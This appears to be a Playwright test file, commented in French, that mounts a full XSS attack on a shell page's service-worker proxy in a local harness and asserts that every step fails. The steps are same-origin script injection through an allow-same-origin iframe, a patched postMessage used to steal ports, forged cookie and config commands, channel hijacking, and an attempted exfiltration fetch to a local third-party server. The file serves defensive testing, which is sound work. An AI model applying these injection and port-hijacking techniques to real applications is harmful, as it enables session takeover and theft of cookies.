// L'ATTAQUE, jouée en entier.
//
// Ce fichier ne simule pas le détournement du proxy : il l'exécute. La
// première version de cette épreuve postait le message frauduleux DEPUIS
// l'iframe, et passait donc pour la mauvaise raison — l'iframe est écartée par
// `isShellClient` sans que rien d'autre n'ait à tenir. Ce n'est pas l'attaque.
//
// L'attaque réelle exploite `allow-same-origin` sur l'iframe applicative :
//
//  1. un XSS de l'application atteint `parent.document` ;
//  2. il y ajoute un `<script src="/app/…">` — MÊME ORIGINE, donc autorisé par
//     la CSP de la coquille (`script-src 'self'`), qui est reproduite ici mot
//     pour mot par la coquille nue ;
//  3. ce script s'exécute DANS LE REALM DE LA COQUILLE : `location.href` est
//     celui de la coquille, `event.source.url` aussi. Aucun critère portant
//     sur l'émetteur ne peut le distinguer du code légitime ;
//  4. il commande le proxy.
//
// L'étape 4 est celle qui doit échouer, et elle ne peut échouer que sur ce que
// l'attaquant NE DÉTIENT PAS : le `MessagePort` privé, créé par la coquille
// avant qu'aucun contenu applicatif n'existe et gardé dans la fermeture de son
// module.
//
// CE FICHIER N'UTILISE PAS `installerCanalCoquille` — ce helper expose
// `window.__coquille.commander`, c'est-à-dire précisément la surface que la
// capacité supprime. L'attaquant n'aurait qu'à l'appeler, et l'épreuve
// passerait pour une raison qui n'existe pas en production. Le canal est donc
// monté ici, dans une fermeture, sans rien exposer de commandable.
import { once } from "node:events";
import { createServer } from "node:http";

import { expect, test } from "@playwright/test";

import { COQUILLE_NUE } from "./coquille-nue.mjs";

const DELAI_SW_MS = 30_000;
// Fenêtre d'observation d'un port qui doit rester MUET. Ce qui rend le silence
// concluant n'est pas sa durée mais la requête témoin qui le suit : elle
// aboutit, donc le worker parlait bien à quelqu'un pendant ce temps.
const FENETRE_SILENCE_MS = 500;

/**
 * Ouvre la coquille nue, installe le worker et attend qu'il prenne le contrôle.
 * @param {import("@playwright/test").Page} page
 */
async function installerWorker(page) {
  await page.goto(COQUILLE_NUE);
  await page.evaluate(async () => {
    const nav = /** @type {any} */ (globalThis).navigator;
    await nav.serviceWorker.register("/sw-proxy.js", { type: "module" });
    await nav.serviceWorker.ready;
  });
  await page.goto(COQUILLE_NUE);
  await page.waitForFunction(
    () => Boolean(/** @type {any} */ (globalThis).navigator.serviceWorker.controller),
    undefined,
    { timeout: DELAI_SW_MS },
  );
}

/**
 * Monte la coquille : canal privé et pont légitime, l'un et l'autre enfermés
 * dans la même fermeture. Rien de commandable n'est exposé — seules le sont
 * des OBSERVATIONS (`__vues`, `__capture`), que l'épreuve relit.
 *
 * Le pont sert `/app/*` : une page piège, et le script de l'attaque avec le
 * type MIME qui le rend exécutable. C'est ce qui rend l'injection réaliste
 * sans qu'aucune VM n'ait à booter.
 * @param {import("@playwright/test").Page} page
 */
async function monterCoquille(page) {
  await page.evaluate(() => {
    const vue = /** @type {any} */ (globalThis);
    // Capturé avant tout : c'est ce qui empêche un `postMessage` remplacé de
    // récupérer le port en `this` au premier envoi qui suit l'injection.
    const poster = MessagePort.prototype.postMessage;

    vue.__vues = [];
    // Ce que l'attaquant aura réussi à capter, s'il capte quoi que ce soit.
    vue.__capture = { descripteurs: [], ports: [], canal: [], tours: [] };

    // Le script INJECTÉ, servi par le faux Rails sous /app/ avec un type MIME
    // exécutable. Il s'exécute dans la coquille : c'est tout l'objet du test.
    const SCRIPT_ATTAQUE = `
      (() => {
        const rapport = { origine: location.href, commandes: [] };
        // Piège 1 : capturer le port du pont au prochain envoi de la coquille.
        const original = MessagePort.prototype.postMessage;
        MessagePort.prototype.postMessage = function (donnees, transfert) {
          window.__capture.ports.push(this);
          return original.call(this, donnees, transfert);
        };
        // Piège 2 : poser notre propre pont et recevoir les descripteurs.
        const canal = new MessageChannel();
        canal.port1.onmessage = (evenement) => {
          window.__capture.descripteurs.push(evenement.data?.type ?? "sans-type");
        };
        canal.port1.start();
        const controleur = navigator.serviceWorker.controller;
        controleur.postMessage({ type: "bridge-port" }, [canal.port2]);
        rapport.commandes.push("bridge-port");
        // Les trois autres commandes, par le même chemin.
        controleur.postMessage({ type: "artifact-config", config: { name: "pirate" } });
        rapport.commandes.push("artifact-config");
        controleur.postMessage({ type: "cookies-document", id: 1, cookie: "vole=1" });
        rapport.commandes.push("cookies-document");
        controleur.postMessage({ type: "session-restauree" });
        rapport.commandes.push("session-restauree");
        // Piège 3 : se faire passer pour la coquille et obtenir SON canal.
        const usurpation = new MessageChannel();
        usurpation.port1.onmessage = (evenement) => {
          window.__capture.canal.push(evenement.data?.type ?? "sans-type");
        };
        usurpation.port1.start();
        controleur.postMessage({ type: "coquille-canal" }, [usurpation.port2]);
        rapport.commandes.push("coquille-canal");
        // Piège 4 : réclamer un TOUR de rétablissement, et y répondre.
        // C'est la manœuvre que le nonce doit rendre inutile — l'intrus
        // s'inscrit forcément après la coquille, donc il répond après elle.
        navigator.serviceWorker.addEventListener("message", (evenement) => {
          if (evenement.data?.type !== "coquille-canal-request") return;
          window.__capture.tours.push(evenement.data.nonce);
          const vole = new MessageChannel();
          vole.port1.onmessage = (recu) => {
            window.__capture.canal.push(recu.data?.type ?? "sans-type");
          };
          vole.port1.start();
          controleur.postMessage(
            { type: "coquille-canal", nonce: evenement.data.nonce },
            [vole.port2],
          );
        });
        navigator.serviceWorker.startMessages?.();
        controleur.postMessage({ type: "coquille-canal-demande" });
        rapport.commandes.push("coquille-canal-demande");
        window.__attaque = rapport;
      })();
    `;

    // Un worker de l'application, servi lui aussi par le faux Rails.
    const SCRIPT_WORKER = `
      const tenter = (url) => fetch(url).then((reponse) => reponse.status, () => "refusé");
      onmessage = async ({ data }) =>
        postMessage({ maison: await tenter("/app/temoin"), tiers: await tenter(data) });
    `;

    const encoder = (texte) => new TextEncoder().encode(texte).buffer;
    /** @param {{ path: string }} descripteur */
    const repondre = (descripteur) => {
      vue.__vues.push(descripteur.path);
      if (descripteur.path === "/app/atelier.js") {
        return {
          status: 200,
          statusText: "OK",
          headers: [["content-type", "text/javascript; charset=utf-8"]],
          body: encoder(SCRIPT_WORKER),
        };
      }
      if (descripteur.path === "/app/attaque.js") {
        return {
          status: 200,
          statusText: "OK",
          headers: [["content-type", "text/javascript; charset=utf-8"]],
          body: encoder(SCRIPT_ATTAQUE),
        };
      }
      return {
        status: 200,
        statusText: "OK",
        headers: [["content-type", "text/html; charset=utf-8"]],
        body: encoder("pont-legitime"),
      };
    };

    /** @type {any} */
    let canal = null;
    const commander = (donnees, transfert = []) =>
      Reflect.apply(poster, canal, [donnees, transfert]);

    const poserPont = () => {
      const paire = new MessageChannel();
      paire.port1.onmessage = (evenement) => {
        const donnees = evenement.data;
        if (donnees?.type !== "http-request") return;
        const reponse = repondre(donnees.descriptor);
        Reflect.apply(poster, paire.port1, [
          { type: "http-response", id: donnees.descriptor.id, ...reponse },
          reponse.body ? [reponse.body] : [],
        ]);
      };
      paire.port1.start();
      commander({ type: "bridge-port" }, [paire.port2]);
    };

    vue.__pret = false;
    const repondreAuTour = (nonce) => {
      const paire = new MessageChannel();
      paire.port1.onmessage = (evenement) => {
        if (evenement.data?.type === "coquille-canal-ok") {
          vue.__pret = true;
          poserPont();
          return;
        }
        if (evenement.data?.type === "bridge-port-request") poserPont();
      };
      paire.port1.start();
      canal = paire.port1;
      vue.navigator.serviceWorker.controller.postMessage({ type: "coquille-canal", nonce }, [
        paire.port2,
      ]);
    };

    // Inscrit AVANT la demande, comme main.js : c'est l'ordre d'inscription
    // qui fait gagner la coquille face à un script injecté plus tard.
    vue.navigator.serviceWorker.addEventListener("message", (evenement) => {
      if (evenement.data?.type === "coquille-canal-request") repondreAuTour(evenement.data.nonce);
    });
    vue.navigator.serviceWorker.startMessages?.();
    vue.navigator.serviceWorker.controller.postMessage({ type: "coquille-canal-demande" });
  });
  await page.waitForFunction(() => /** @type {any} */ (globalThis).__pret, undefined, {
    timeout: 10_000,
  });
}

/**
 * Joue l'attaque de bout en bout et rend ce qu'elle a obtenu.
 * @param {import("@playwright/test").Page} page
 * @param {number} fenetre
 */
function jouerAttaque(page, fenetre) {
  return page.evaluate(async (attente) => {
    const vue = /** @type {any} */ (globalThis);

    // 1. Le XSS applicatif : une page servie sous /app/, dans l'iframe.
    const cadre = vue.document.createElement("iframe");
    cadre.src = "/app/piege";
    vue.document.body.append(cadre);
    await new Promise((resoudre) => cadre.addEventListener("load", resoudre));
    const interne = cadre.contentWindow;

    // 2. Depuis l'iframe, injecter un script SAME-ORIGIN dans le DOM du parent.
    //    Script INLINE dans le document applicatif — la CSP que le proxy y
    //    injecte porte `'unsafe-inline'` mais pas `'unsafe-eval'`, donc `eval`
    //    serait refusé. Ce script atteint `parent.document` parce que l'iframe
    //    porte `allow-same-origin` : c'est le cœur du problème.
    const amorce = interne.document.createElement("script");
    amorce.textContent = `
      (() => {
        const parentDoc = parent.document;
        const balise = parentDoc.createElement("script");
        balise.src = "/app/attaque.js";
        balise.addEventListener("load", () => { parent.__injection = "charge"; });
        balise.addEventListener("error", () => { parent.__injection = "refuse"; });
        parentDoc.head.append(balise);
      })();
    `;
    interne.document.body.append(amorce);

    // 3. Laisser au worker le temps de livrer, s'il devait livrer.
    await new Promise((resoudre) => setTimeout(resoudre, Number(attente)));

    // 4. Requête témoin : le pont légitime doit servir, et lui seul.
    const reponse = await vue.fetch("/app/temoin");
    const corpsTemoin = await reponse.text();

    return {
      injecte: vue.__injection ?? "aucune",
      attaque: vue.__attaque ?? null,
      capture: {
        descripteurs: vue.__capture.descripteurs,
        ports: vue.__capture.ports.length,
        canal: vue.__capture.canal,
        tours: vue.__capture.tours,
      },
      statutTemoin: reponse.status,
      corpsTemoin,
      vues: vue.__vues,
    };
  }, fenetre);
}

test.describe("Frontière coquille / application", () => {
  test.describe.configure({ mode: "serial" });

  /** @type {import("@playwright/test").Page} */
  let page;
  /** @type {any} */
  let resultat;

  test.beforeAll(async ({ browser }) => {
    page = await browser.newPage();
    await installerWorker(page);
    await monterCoquille(page);
    resultat = await jouerAttaque(page, FENETRE_SILENCE_MS);
  });

  test.afterAll(async () => {
    await page?.close();
  });

  test("l'injection RÉUSSIT : le script applicatif s'exécute dans la coquille", () => {
    // Si cette épreuve tombe, toutes les suivantes deviennent creuses : elles
    // constateraient l'échec d'une attaque qui n'a pas eu lieu. Elle affirme
    // donc explicitement ce que la CSP de la coquille autorise.
    expect(resultat.injecte, "le script applicatif est chargé et exécuté").toBe("charge");
    expect(resultat.attaque, "le script a bien tourné dans le document parent").not.toBeNull();
    expect(resultat.attaque.origine, "il s'exécute à l'URL DE LA COQUILLE").toContain(
      "coquille=nue",
    );
    expect(
      resultat.attaque.commandes,
      "il a tenté les quatre commandes, puis l'usurpation",
    ).toEqual([
      "bridge-port",
      "artifact-config",
      "cookies-document",
      "session-restauree",
      "coquille-canal",
      "coquille-canal-demande",
    ]);
  });

  test("le pont ne lui est jamais livré : aucun descripteur, aucun cookie", () => {
    expect(
      resultat.capture.descripteurs,
      "le port frauduleux n'a rien reçu — c'est là que passeraient les cookies HttpOnly",
    ).toEqual([]);
  });

  test("le port privé ne fuit pas par un postMessage remplacé", () => {
    // Le second piège : remplacer `MessagePort.prototype.postMessage` pour que
    // le prochain envoi de la coquille livre le port en `this`. `Reflect.apply`
    // sur la référence capturée au démarrage rend le piège inopérant.
    expect(resultat.capture.ports, "aucun port n'est passé par la fonction remplacée").toBe(0);
  });

  test("le pont légitime sert toujours : l'attaque ne l'a pas remplacé", () => {
    expect(resultat.statutTemoin).toBe(200);
    expect(resultat.corpsTemoin, "la réponse vient bien du pont de la coquille").toContain(
      "pont-legitime",
    );
    expect(resultat.vues, "la requête témoin a été vue par le pont légitime").toContain(
      "/app/temoin",
    );
  });

  test("il ne peut pas non plus USURPER le canal de la coquille", () => {
    // Dernière porte publique : proposer son propre canal. Une proposition
    // SPONTANÉE n'est plus jamais adoptée — il faut le nonce d'un tour que le
    // worker seul ouvre.
    expect(resultat.capture.canal, "le canal usurpé ne reçoit rien").toEqual([]);
  });

  test("il n'obtient même pas de TOUR de rétablissement", () => {
    // Le worker n'ouvre un tour que s'il n'a pas de canal utilisable. Tant que
    // la coquille qui commande est vivante — et l'intrus s'exécute DEDANS —
    // aucun nonce n'est émis. La manœuvre « réveiller le worker et parler le
    // premier » n'a plus de prise.
    expect(resultat.capture.tours, "aucun nonce n'a été émis").toEqual([]);
  });

  test("la configuration d'artefacts n'a pas été détournée", async () => {
    // `artifact-config` nomme le cache d'artefacts : l'accepter d'un intrus
    // reviendrait à lui laisser désigner ce que la VM lira.
    const caches = await page.evaluate(() => /** @type {any} */ (globalThis).caches.keys());
    expect(
      caches.some((nom) => String(nom).includes("pirate")),
      "aucun cache ne porte l'identité déclarée par l'attaquant",
    ).toBe(false);
  });
});

// CE QUE LE FILTRE D'URL NE POUVAIT PAS FAIRE, mesuré plutôt qu'affirmé.
//
// Les épreuves ci-dessus constatent que l'attaque échoue. Elles ne disent pas
// POURQUOI le filtre d'URL ne suffisait pas. Celle-ci le tranche, sur le code
// de production, sans rien y affaiblir : un client coquille qui n'a PAS établi
// de canal — l'état exact d'un worker qui vient de redémarrer — se voit tout de
// même émettre un nonce, à l'URL de la coquille, sans que rien ne distingue le
// code légitime d'un script injecté au même endroit.
//
// Et elle vérifie l'autre moitié : la proposition SPONTANÉE, elle, est refusée
// même dans cet état. C'est ce qui a changé.
test.describe("Ce que l'URL de l'émetteur ne dit pas", () => {
  test.describe.configure({ mode: "serial" });

  /** @type {import("@playwright/test").Page} */
  let page;

  test.beforeAll(async ({ browser }) => {
    page = await browser.newPage();
    await installerWorker(page);
  });

  test.afterAll(async () => {
    await page?.close();
  });

  test("une proposition spontanée est refusée, worker sans canal compris", async () => {
    const recu = await page.evaluate(async () => {
      const vue = /** @type {any} */ (globalThis);
      const canal = new MessageChannel();
      /** @type {string[]} */
      const messages = [];
      canal.port1.onmessage = (evenement) => messages.push(evenement.data?.type);
      canal.port1.start();
      // Aucun nonce : c'est exactement ce que le worker adoptait autrefois.
      vue.navigator.serviceWorker.controller.postMessage({ type: "coquille-canal" }, [canal.port2]);
      await new Promise((resoudre) => setTimeout(resoudre, 500));
      return messages;
    });
    expect(recu, "rien n'est adopté sans nonce").toEqual([]);
  });

  test("le nonce, lui, part bien à l'URL de la coquille", async () => {
    // La mesure qui explique tout le reste : le worker ne peut pas viser mieux
    // qu'un CLIENT, et le script injecté vit dans le même client que nous. Ce
    // qui les départage est l'ordre d'inscription des écouteurs, pas l'adresse.
    const nonce = await page.evaluate(async () => {
      const vue = /** @type {any} */ (globalThis);
      /** @type {string[]} */
      const nonces = [];
      vue.navigator.serviceWorker.addEventListener("message", (evenement) => {
        if (evenement.data?.type === "coquille-canal-request") nonces.push(evenement.data.nonce);
      });
      vue.navigator.serviceWorker.startMessages?.();
      vue.navigator.serviceWorker.controller.postMessage({ type: "coquille-canal-demande" });
      await new Promise((resoudre) => setTimeout(resoudre, 500));
      return nonces;
    });
    expect(nonce.length, "un tour a bien été ouvert vers ce client").toBeGreaterThan(0);
    expect(typeof nonce[0], "et il porte un nonce").toBe("string");
  });
});

test("une coquille affichée dans un CADRE n'obtient aucun canal", async ({ page }) => {
  // L'application peut afficher l'adresse de la coquille dans un cadre à elle
  // et y inscrire son écouteur avant le nôtre : l'argument d'ordre tombe. Ce
  // qui la trahit est `Client.frameType`, d'où les trois moteurs.
  await installerWorker(page);
  const recus = await page.evaluate(async (adresse) => {
    const vue = /** @type {any} */ (globalThis);
    const cadre = vue.document.createElement("iframe");
    cadre.src = adresse;
    vue.document.body.append(cadre);
    await new Promise((resoudre) => cadre.addEventListener("load", resoudre));
    /** @type {string[]} */
    const journal = [];
    const conteneurs = {
      cadre: cadre.contentWindow.navigator.serviceWorker,
      page: vue.navigator.serviceWorker,
    };
    for (const [nom, conteneur] of Object.entries(conteneurs)) {
      conteneur.addEventListener("message", (recu) => journal.push(`${nom} ${recu.data?.type}`));
      conteneur.startMessages();
    }
    const demander = async (conteneur) => {
      conteneur.controller.postMessage({ type: "coquille-canal-demande" });
      await new Promise((resoudre) => setTimeout(resoudre, 500));
      return journal.splice(0);
    };
    return { cadre: await demander(conteneurs.cadre), page: await demander(conteneurs.page) };
  }, COQUILLE_NUE);
  expect(recus.cadre, "la demande du cadre n'ouvre aucun tour").toEqual([]);
  expect(recus.page, "le tour de la page n'est adressé qu'à elle").toEqual([
    "page coquille-canal-request",
  ]);
});

test("ni un worker ni un cadre n'écrit à un tiers pour l'application", async ({ page }) => {
  // Aucun des deux n'hérite de la politique de la page qui l'ouvre : il prend
  // celle de la réponse qui le porte. Le tiers accepte tout, si bien que seule
  // notre politique peut l'arrêter.
  /** @type {string[]} */
  const recues = [];
  const tiers = createServer((requete, reponse) => {
    recues.push(String(requete.url));
    reponse
      .writeHead(200, {
        "Access-Control-Allow-Origin": "*",
        "Cross-Origin-Resource-Policy": "cross-origin",
      })
      .end();
  }).listen(0, "127.0.0.1");
  await once(tiers, "listening");
  const { port } = /** @type {import("node:net").AddressInfo} */ (tiers.address());
  try {
    await installerWorker(page);
    await monterCoquille(page);
    const verdict = await page.evaluate(async (adresse) => {
      const vue = /** @type {any} */ (globalThis);
      const cadre = vue.document.createElement("iframe");
      cadre.src = "/app/piege";
      vue.document.body.append(cadre);
      await new Promise((resoudre) => cadre.addEventListener("load", resoudre));
      const lancer = () =>
        new Promise((resoudre, rejeter) => {
          const atelier = new cadre.contentWindow.Worker("/app/atelier.js");
          atelier.onmessage = (recu) => resoudre(recu.data);
          atelier.onerror = () => rejeter(new Error("le worker n'a pas démarré"));
          atelier.postMessage(adresse);
        });
      // Un seul réessai : sous charge, Chromium refuse parfois le script d'un
      // worker (ERR_BLOCKED_BY_RESPONSE) que la relecture accepte. Mesuré deux
      // fois sur 250, et déjà avant que ce script ne porte notre politique.
      const atelier = await lancer().catch(lancer);
      // Une page de l'hébergeur, sans rapport avec l'application : son `fetch`
      // obéit à SA politique, pas à celle du script qui l'appelle.
      const emprunter = async (page) => {
        const emprunte = cadre.contentDocument.createElement("iframe");
        emprunte.src = page;
        cadre.contentDocument.body.append(emprunte);
        await new Promise((resoudre) => emprunte.addEventListener("load", resoudre));
        return emprunte.contentWindow.fetch(adresse).then(
          (reponse) => reponse.status,
          () => "refusé",
        );
      };
      return {
        atelier,
        fichier: await emprunter("/main.js"),
        absente: await emprunter("/disks/nulle-part"),
      };
    }, `http://localhost:${port}/fuite?secret=1`);
    expect(verdict, "Rails répond, le tiers est refusé").toEqual({
      atelier: { maison: 200, tiers: "refusé" },
      fichier: "refusé",
      absente: "refusé",
    });
    expect(recues, "et rien n'est parti").toEqual([]);
    // Témoin : la coquille ouverte comme page garde la sienne, qui autorise
    // WebAssembly. Celle de l'application l'interdit, et v86 ne démarrerait plus.
    const wasm = await page.evaluate(() => {
      const vue = /** @type {any} */ (globalThis);
      return Boolean(new vue.WebAssembly.Module(new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0])));
    });
    expect(wasm, "la coquille n'est pas bridée").toBe(true);
  } finally {
    tiers.close();
  }
});
